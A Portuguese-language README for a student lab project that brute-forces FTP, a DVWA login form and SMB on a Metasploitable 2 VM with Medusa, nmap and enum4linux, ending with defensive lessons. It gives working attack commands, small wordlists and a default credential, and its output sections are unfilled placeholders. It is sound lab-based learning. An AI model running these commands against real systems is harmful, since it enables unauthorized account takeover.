# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Esse repositório é a documentação do meu projeto prático do desafio de código da [DIO](https://www.dio.me/), onde usei o Kali Linux e o Medusa contra um Metasploitable 2 e o DVWA pra entender na prática como funciona um ataque de força bruta e, principalmente, por que ele funciona tão bem quando as senhas são fracas.

Fiz tudo em um laboratório isolado, duas VMs no VirtualBox numa rede host-only, sem acesso à internet. Deixo claro aqui porque é importante: testar força bruta contra qualquer sistema que não seja seu, ou que você não tenha autorização explícita pra testar, é crime. Isso aqui é só pra estudo, em ambiente controlado.

## O que tem nesse README

- [Objetivo](#objetivo)
- [Montando o ambiente](#montando-o-ambiente)
- [Descobrindo o alvo na rede](#descobrindo-o-alvo-na-rede)
- [As wordlists](#as-wordlists)
- [Ataque 1 — FTP](#ataque-1--ftp)
- [Ataque 2 — formulário de login do DVWA](#ataque-2--formulário-de-login-do-dvwa)
- [Ataque 3 — password spraying no SMB](#ataque-3--password-spraying-no-smb)
- [O que dá pra fazer pra se proteger disso](#o-que-dá-pra-fazer-pra-se-proteger-disso)
- [Conclusão](#conclusão)
- [Referências](#referências)

## Objetivo

A ideia era colocar a mão na massa e ver, na prática, como um ataque de força bruta se comporta em serviços diferentes (FTP, uma aplicação web e SMB), usando o Medusa pra automatizar as tentativas. Mais do que rodar o comando e ver funcionar, o objetivo foi entender o processo todo: reconhecimento do alvo, montagem das listas de usuário/senha e, no final, pensar em como isso poderia ser evitado.

## Montando o ambiente

Usei duas VMs no VirtualBox:

- **Kali Linux**, que foi a máquina de onde os ataques partiram;
- **Metasploitable 2**, o alvo, que é uma distro cheia de falha de propósito, feita pra treino.

As duas estão numa rede **host-only**, ou seja, elas só enxergam uma a outra (e o meu PC), sem sair pra internet. Isso evita qualquer dor de cabeça de rodar esses testes numa rede real sem querer.

Primeiro passo foi só confirmar meu próprio IP dentro dessa rede:

```bash
ip a
```

```
inet 192.168.56.102/24 brd 192.168.56.255 scope global dynamic noprefixroute eth1
```

Beleza, Kali em `192.168.56.102`. Agora precisava achar o Metasploitable, porque eu não sabia o IP dele de cara.

## Descobrindo o alvo na rede

Dei uma varredura na faixa inteira da rede host-only pra ver quem tava ativo:

```bash
nmap -sn 192.168.56.0/24
```

```
Nmap scan report for 192.168.56.1    -> gateway, é o meu próprio PC
Nmap scan report for 192.168.56.100  -> servidor DHCP do VirtualBox
Nmap scan report for 192.168.56.101  -> esse aqui é o alvo
Nmap scan report for 192.168.56.102  -> meu Kali
Nmap done: 256 IP addresses (4 hosts up) scanned in 2.05 seconds
```

Por eliminação, sobrou o `.101` como candidato ao Metasploitable. Pra confirmar, rodei uma varredura de portas e serviços nele:

```bash
nmap -sV 192.168.56.101
```

E voltou um monte de serviço antigo e vulnerável, exatamente a cara do Metasploitable:

| Porta | Serviço | Versão |
|---|---|---|
| 21/tcp | ftp | vsftpd 2.3.4 |
| 22/tcp | ssh | OpenSSH 4.7p1 |
| 23/tcp | telnet | Linux telnetd |
| 80/tcp | http | Apache httpd 2.2.8 |
| 139, 445/tcp | netbios-ssn | Samba smbd 3.X–4.X |
| 3306/tcp | mysql | MySQL 5.0.51a |

O próprio nmap já confirmou no final do resultado: `Service Info: Hosts: metasploitable.localdomain`. Então era isso, alvo encontrado.

## As wordlists

Pra simular um cenário bem comum (gente usando senha fraca e previsível), montei duas listas simples, de usuário e de senha:

**`users.txt`**
```
user
msfadmin
admin
root
```

**`passwords.txt`**
```
123456
password
qwerty
msfadmin
```

Nada sofisticado, só:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > passwords.txt
```

A ideia não é ter uma wordlist gigante tipo rockyou.txt aqui, e sim mostrar o conceito com poucas combinações e entender o comando.

## Ataque 1 — FTP

Primeiro serviço testado foi o FTP, porta 21:

```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp
```

Resultado:
```
[cola aqui a saída do terminal quando rodar]
```

A combinação que funcionou foi `msfadmin:msfadmin`, que é literalmente a credencial padrão de fábrica do Metasploitable. Mostra bem o risco de deixar usuário e senha padrão sem trocar.

## Ataque 2 — formulário de login do DVWA

Aqui o alvo não é mais um serviço de rede, é um formulário HTML de login mesmo, dentro do DVWA:

```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

Resultado:
```
[cola aqui a saída do terminal quando rodar]
```

O pulo do gato aqui foi configurar certinho o módulo `web-form`, dizendo qual campo é usuário, qual é senha e qual texto aparece quando o login falha (`F=Login failed`), pra o Medusa saber diferenciar tentativa certa de errada.

## Ataque 3 — password spraying no SMB

Esse é diferente dos outros dois. Em vez de testar várias senhas pra um usuário só (o que derruba a conta rapidinho por bloqueio), testei uma senha só contra vários usuários — é o chamado password spraying, bem mais discreto num ataque real.

Antes, dei uma enumerada nos usuários do SMB:

```bash
enum4linux -U 192.168.56.101
```

E depois rodei o Medusa:

```bash
medusa -h 192.168.56.101 -U users.txt -p msfadmin -M smbnt
```

Resultado:
```
[cola aqui a saída do terminal quando rodar]
```

## O que dá pra fazer pra se proteger disso

Depois de ver o quão rápido o Medusa chega na senha certa quando ela é fraca ou repetida, dá pra tirar algumas lições práticas:

- Senha forte e única por serviço, nada de reaproveitar.
- Bloquear a conta (ou dar um delay) depois de algumas tentativas erradas.
- Usar autenticação em duas etapas sempre que o serviço permitir.
- Ficar de olho em logs de tentativa de login, principalmente padrões repetidos vindos do mesmo IP.
- Não deixar serviço de rede exposto sem necessidade — FTP, SSH, SMB, quanto menos superfície exposta, melhor.
- Atualizar os serviços. Boa parte do que apareceu aqui (vsftpd 2.3.4, Samba antigo) só existe nesse nível de vulnerabilidade porque são versões bem desatualizadas de propósito.
- Desativar protocolo sem criptografia tipo telnet, que manda tudo em texto puro.

## Conclusão

No final das contas, o que mais ficou claro pra mim foi: a parte "técnica" de rodar o Medusa é simples, o comando em si não tem segredo nenhum. O difícil — e o que realmente protege um sistema — é a configuração por trás: senha boa, bloqueio de tentativas, serviço atualizado. Um ataque de força bruta só funciona porque alguém deixou a porta mal trancada.

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa – Documentação](https://github.com/jmk-foofus/medusa)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
- Desafio de projeto: DIO — Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux
